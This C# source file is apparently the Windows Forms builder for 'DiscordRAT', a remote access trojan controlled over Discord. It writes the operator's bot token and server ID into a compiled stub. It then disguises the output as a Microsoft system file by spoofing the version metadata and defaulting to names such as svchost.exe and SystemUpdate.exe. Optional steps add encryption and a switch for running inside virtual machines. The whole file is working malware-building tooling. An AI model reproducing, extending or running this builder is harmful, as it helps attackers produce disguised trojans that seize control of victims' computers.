using dnlib.DotNet;
using dnlib.DotNet.Emit;
using System;
using System.Collections.Generic;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.Http;
using System.Reflection;
using System.Threading.Tasks;
using System.Web.Script.Serialization;
using System.Windows.Forms;

namespace builder
{
    /// <summary>
    /// Builds a client payload: loads the compiled stub, rewrites the three settings literals,
    /// optionally replaces the PE version resource, and writes the result to the path the operator
    /// picks in the save dialog.
    /// </summary>
    internal partial class Form1 : Form
    {
        /// <summary>
        /// Stub names in lookup order. <c>DiscordRAT.exe</c> is what the project emits now;
        /// the other two are the old name and the GitHub-renamed release asset, kept so a
        /// release downloaded before the rename still builds.
        /// </summary>
        private static readonly string[] StubNames = { "DiscordRAT.exe", "Discord.rat.exe", "Discord rat.exe" };

        private const string OutputName = "SystemUpdate.exe";
        private const string SettingsType = "Discord_rat.settings";

        /// <summary>Boring descriptions a Windows process actually carries.</summary>
        private static readonly string[] Descriptions =
        {
            "Windows Host Process",
            "Host Process for Windows Services",
            "Windows Service Host",
            "Microsoft Windows Operating System",
            "Windows Explorer"
        };

        /// <summary>Product strings from signed Microsoft binaries.</summary>
        private static readonly string[] Products =
        {
            "Microsoft\u00AE Windows\u00AE Operating System",
            "Microsoft Windows Operating System",
            "Windows 10 Pro"
        };

        /// <summary>Build numbers in use on supported Windows 10 and 11 releases.</summary>
        private static readonly string[] Versions =
        {
            "10.0.19041.1",
            "10.0.19045.1",
            "10.0.22621.1",
            "10.0.18362.1",
            "10.0.17763.1"
        };

        /// <summary>Names that already live in System32, used when the operator left the field empty.</summary>
        private static readonly string[] SystemNames =
        {
            "svchost.exe",
            "RuntimeBroker.exe",
            "SearchIndexer.exe",
            "SystemUpdate.exe"
        };

        private static readonly Color Success = Color.FromArgb(16, 124, 16);
        private static readonly Color Error = Color.FromArgb(164, 0, 0);
        private static readonly Color Neutral = Color.FromArgb(32, 32, 32);

        /// <summary>One instance is enough; every call happens on the UI thread.</summary>
        private static readonly Random Dice = new Random();

        private bool building;

        public Form1()
        {
            InitializeComponent();
            Shown += Form1_Shown;
        }

        /// <summary>
        /// Asks GitHub for the latest release after the window is up. The check runs off the UI
        /// thread and a failure leaves the status line untouched.
        /// </summary>
        private async void Form1_Shown(object sender, EventArgs e)
        {
            Version current = Assembly.GetExecutingAssembly().GetName().Version;
            Updater.ReleaseInfo release = await Task.Run(() => Updater.Check(current));
            if (release == null || IsDisposed)
            {
                return;
            }
            btnUpdate.Text = "Update to " + release.Tag;
            btnUpdate.Tag = release;
            btnUpdate.Visible = true;
        }

        /// <summary>
        /// Downloads the newer builder and hands the swap to the updater script, then exits so
        /// the running image is no longer locked.
        /// </summary>
        private async void btnUpdate_Click(object sender, EventArgs e)
        {
            Updater.ReleaseInfo release = btnUpdate.Tag as Updater.ReleaseInfo;
            if (release == null)
            {
                return;
            }
            btnUpdate.Enabled = false;
            SetStatus("Downloading " + release.Tag + "...", Neutral);
            bool started = await Task.Run(() => Updater.Apply(release));
            if (!started)
            {
                btnUpdate.Enabled = true;
                SetStatus("Update failed. Still on " + Assembly.GetExecutingAssembly().GetName().Version, Error);
                return;
            }
            Application.Exit();
        }

        /// <summary>
        /// Checks the bot token against the Discord API. A 200 proves the token works before a
        /// payload is built; a 401 means the operator pasted something else.
        /// </summary>
        private async void btnTestToken_Click(object sender, EventArgs e)
        {
            string token = txtToken.Text.Trim();
            if (token.Length < 20)
            {
                SetStatus("Bot token is missing or too short.", Error);
                return;
            }
            btnTestToken.Enabled = false;
            SetStatus("Checking token...", Neutral);
            try
            {
                using (HttpClient client = new HttpClient())
                {
                    client.Timeout = TimeSpan.FromSeconds(10);
                    client.DefaultRequestHeaders.TryAddWithoutValidation("Authorization", "Bot " + token);
                    client.DefaultRequestHeaders.TryAddWithoutValidation(
                        "User-Agent", "DiscordRAT-Reborn-builder");
                    using (HttpResponseMessage response = await client.GetAsync(
                        "https://discord.com/api/v10/users/@me"))
                    {
                        if (response.StatusCode == HttpStatusCode.OK)
                        {
                            string body = await response.Content.ReadAsStringAsync();
                            JavaScriptSerializer serializer = new JavaScriptSerializer();
                            Dictionary<string, object> data =
                                serializer.Deserialize<Dictionary<string, object>>(body);
                            string name = data != null && data.ContainsKey("username")
                                ? Convert.ToString(data["username"])
                                : "unknown";
                            SetStatus("Token valid: " + name, Success);
                        }
                        else if (response.StatusCode == HttpStatusCode.Unauthorized)
                        {
                            SetStatus("Invalid token.", Error);
                        }
                        else
                        {
                            SetStatus("Token check: HTTP " + (int)response.StatusCode, Error);
                        }
                    }
                }
            }
            catch (Exception error)
            {
                SetStatus("Token check failed: " + error.Message, Error);
            }
            finally
            {
                btnTestToken.Enabled = true;
            }
        }

        /// <summary>True when the value is a 17-20 digit snowflake.</summary>
        private static bool IsSnowflake(string value)
        {
            return value.Length >= 17 && value.Length <= 20 && value.All(char.IsDigit);
        }

        /// <summary>Reveals or masks the token field.</summary>
        private void chkShowToken_CheckedChanged(object sender, EventArgs e)
        {
            txtToken.UseSystemPasswordChar = !chkShowToken.Checked;
        }

        /// <summary>Rejects everything that is not a digit; a guild id has no other character.</summary>
        private void txtGuild_KeyPress(object sender, KeyPressEventArgs e)
        {
            if (!char.IsControl(e.KeyChar) && !char.IsDigit(e.KeyChar))
            {
                e.Handled = true;
            }
        }

        /// <summary>Metadata editing is only meaningful when the spoof box is ticked.</summary>
        private void chkSpoof_CheckedChanged(object sender, EventArgs e)
        {
            grpMetadata.Enabled = chkSpoof.Checked;
            btnRandomize.Enabled = chkSpoof.Checked;
        }

        /// <summary>
        /// Fills every metadata field with a plausible Microsoft value. The operator can then edit
        /// any of them by hand before building.
        /// </summary>
        private void btnRandomize_Click(object sender, EventArgs e)
        {
            string version = Pick(Versions);
            txtFileDescription.Text = Pick(Descriptions);
            txtProductName.Text = Pick(Products);
            txtCompanyName.Text = "Microsoft Corporation";
            txtLegalCopyright.Text = "\u00A9 Microsoft Corporation. All rights reserved.";
            string output = NormalizeOutputName(txtOutput.Text);
            txtOriginalFilename.Text = string.IsNullOrEmpty(output) ? Pick(SystemNames) : output;
            txtFileVersion.Text = version;
            txtProductVersion.Text = version;
        }

        /// <summary>Writes the status line in the colour that matches the outcome.</summary>
        private void SetStatus(string text, Color color)
        {
            lblStatus.ForeColor = color;
            lblStatus.Text = text;
        }

        /// <summary>Reads one random entry. Kept separate so the call sites stay one line.</summary>
        private static string Pick(string[] values)
        {
            return values[Dice.Next(values.Length)];
        }

        /// <summary>
        /// Keeps the operator's output name usable as a file name: strips any directory part and
        /// appends <c>.exe</c> when it is missing. Returns empty when nothing usable is left.
        /// </summary>
        private static string NormalizeOutputName(string raw)
        {
            string name = (raw ?? string.Empty).Trim();
            if (name.Length == 0)
            {
                return string.Empty;
            }
            int slash = name.LastIndexOfAny(new[] { '\\', '/' });
            if (slash >= 0)
            {
                name = name.Substring(slash + 1);
            }
            foreach (char invalid in Path.GetInvalidFileNameChars())
            {
                name = name.Replace(invalid.ToString(), string.Empty);
            }
            if (name.Length == 0)
            {
                return string.Empty;
            }
            if (!name.EndsWith(".exe", StringComparison.OrdinalIgnoreCase))
            {
                name += ".exe";
            }
            return name;
        }

        /// <summary>Snapshots the seven fields from the form into the object the writer consumes.</summary>
        private FileMetadata ReadMetadata()
        {
            return new FileMetadata
            {
                FileDescription = txtFileDescription.Text.Trim(),
                ProductName = txtProductName.Text.Trim(),
                CompanyName = txtCompanyName.Text.Trim(),
                LegalCopyright = txtLegalCopyright.Text.Trim(),
                OriginalFilename = txtOriginalFilename.Text.Trim(),
                FileVersion = txtFileVersion.Text.Trim(),
                ProductVersion = txtProductVersion.Text.Trim()
            };
        }

        /// <summary>
        /// Validates both fields, asks for a destination, then patches a temporary copy and moves
        /// it into place. Nothing is written to the chosen path unless the whole build succeeded.
        /// </summary>
        private async void btnBuild_Click(object sender, EventArgs e)
        {
            if (building)
            {
                return;
            }
            string token = txtToken.Text.Trim();
            string guild = txtGuild.Text.Trim();
            if (token.Length < 20)
            {
                SetStatus("Bot token is missing or too short.", Error);
                return;
            }
            if (guild.Length < 17 || guild.Length > 20 || !IsSnowflake(guild))
            {
                SetStatus("Guild ID must be 17-20 digits.", Error);
                return;
            }
            string stub = ResolveStub();
            if (stub == null)
            {
                SetStatus("Payload stub not found. Put " + StubNames[0] + " next to builder.exe.", Error);
                return;
            }
            FileMetadata metadata = null;
            if (chkSpoof.Checked)
            {
                metadata = ReadMetadata();
                if (metadata.IsEmpty)
                {
                    SetStatus("Metadata is empty. Click Randomize Metadata or fill a field.", Error);
                    return;
                }
            }

            string outPath;
            using (SaveFileDialog dialog = new SaveFileDialog())
            {
                dialog.Title = "Save payload";
                dialog.Filter = "Executable (*.exe)|*.exe";
                dialog.FileName = NormalizeOutputName(txtOutput.Text);
                if (dialog.FileName.Length == 0)
                {
                    dialog.FileName = OutputName;
                }
                dialog.DefaultExt = "exe";
                dialog.AddExtension = true;
                dialog.OverwritePrompt = true;
                // the operator picks the destination; cancel writes nothing at all
                if (dialog.ShowDialog(this) != DialogResult.OK)
                {
                    SetStatus("Build cancelled.", Neutral);
                    return;
                }
                outPath = dialog.FileName;
            }
            bool allowVm = chkBypassVm.Checked;
            bool encrypt = chkEncrypt.Checked;
            SetBuilding(true);
            SetStatus("Building...", Neutral);
            // dnlib cannot rewrite a file that is loaded, and BeginUpdateResource cannot touch a
            // file another handle holds, so the work happens on a temp copy and lands in one move.
            string temporary = Path.Combine(Path.GetTempPath(), "ratbuild-" + Guid.NewGuid().ToString("N") + ".exe");
            string encryptionNote = null;
            try
            {
                await Task.Run(delegate
                {
                    try
                    {
                        // order matters: the token and guild patch rewrites managed literals,
                        // so it has to run on the plain assembly. Encryption wraps whatever the
                        // earlier steps produced, and would make those literals unreachable.
                        Patch(stub, temporary, token, guild, allowVm);
                        if (metadata != null)
                        {
                            VersionInfo.Apply(temporary, metadata);
                        }
                        if (encrypt)
                        {
                            string note;
                            if (Crypter.Apply(temporary, outPath, out note))
                            {
                                return;
                            }
                            // a missing compiler must not cost the operator the whole build;
                            // the payload is still usable, just without the wrapper
                            encryptionNote = note;
                        }
                        File.Copy(temporary, outPath, true);
                    }
                    finally
                    {
                        if (File.Exists(temporary))
                        {
                            File.Delete(temporary);
                        }
                    }
                });
                if (encryptionNote == null)
                {
                    SetStatus("Done. " + outPath, Success);
                }
                else
                {
                    SetStatus("Saved unencrypted: " + encryptionNote, Error);
                }
            }
            catch (Exception error)
            {
                Exception root = error;
                while (root.InnerException != null) root = root.InnerException;
                SetStatus("Build failed: " + root.Message, Error);
            }
            finally
            {
                SetBuilding(false);
            }
        }

        /// <summary>Locks the form while the patch runs on a worker thread.</summary>
        private void SetBuilding(bool active)
        {
            building = active;
            btnBuild.Enabled = !active;
            btnBuild.Text = active ? "Building..." : "Build Payload";
            btnTestToken.Enabled = !active;
            txtToken.ReadOnly = active;
            txtGuild.ReadOnly = active;
            txtOutput.ReadOnly = active;
            chkShowToken.Enabled = !active;
            chkBypassVm.Enabled = !active;
            chkEncrypt.Enabled = !active;
            chkSpoof.Enabled = !active;
            btnRandomize.Enabled = !active && chkSpoof.Checked;
            grpMetadata.Enabled = !active && chkSpoof.Checked;
        }

        /// <summary>
        /// Finds the compiled stub. The upstream builder only looked at
        /// <c>CurrentDirectory\Release</c>, which misses a normal Release build.
        /// </summary>
        private static string ResolveStub()
        {
            string baseDir = AppDomain.CurrentDomain.BaseDirectory;
            string[] folders =
            {
                baseDir,
                Path.Combine(baseDir, "Release"),
                Environment.CurrentDirectory,
                Path.Combine(Environment.CurrentDirectory, "Release"),
                Path.GetFullPath(Path.Combine(baseDir, @"..\..\..\..\Discord rat\bin\Release"))
            };
            foreach (string folder in folders)
            {
                foreach (string name in StubNames)
                {
                    string candidate = Path.Combine(folder, name);
                    if (File.Exists(candidate))
                    {
                        return candidate;
                    }
                }
            }
            return null;
        }

        /// <summary>
        /// Rewrites the three <c>ldstr</c> operands in <c>settings</c>. Setting them by index
        /// breaks if the compiler ever reorders the field initialisers, so the literals are
        /// located by opcode instead. The third literal is <c>AllowVm</c>: "1" when the
        /// operator ticked "Allow VM", empty otherwise.
        /// </summary>
        private static void Patch(string stub, string outPath, string token, string guild, bool allowVm)
        {
            AssemblyDef assembly = AssemblyDef.Load(stub);
            TypeDef settings = FindSettingsType(assembly);
            if (settings == null)
            {
                throw new InvalidOperationException("Stub has no " + SettingsType + " type.");
            }
            MethodDef initializer = settings.FindMethod(".cctor");
            if (initializer == null || initializer.Body == null)
            {
                throw new InvalidOperationException("Stub settings type has no static constructor.");
            }
            List<Instruction> literals = new List<Instruction>();
            foreach (Instruction instruction in initializer.Body.Instructions)
            {
                if (instruction.OpCode == OpCodes.Ldstr)
                {
                    literals.Add(instruction);
                }
            }
            if (literals.Count < 3)
            {
                throw new InvalidOperationException("Stub settings type does not hold three string literals.");
            }
            literals[0].Operand = token;
            literals[1].Operand = guild;
            literals[2].Operand = allowVm ? "1" : string.Empty;
            assembly.Write(outPath);
        }

        /// <summary>The single module that carries the settings type.</summary>
        private static TypeDef FindSettingsType(AssemblyDef assembly)
        {
            foreach (ModuleDef module in assembly.Modules)
            {
                foreach (TypeDef type in module.GetTypes())
                {
                    if (type.FullName == SettingsType)
                    {
                        return type;
                    }
                }
            }
            return null;
        }
    }
}
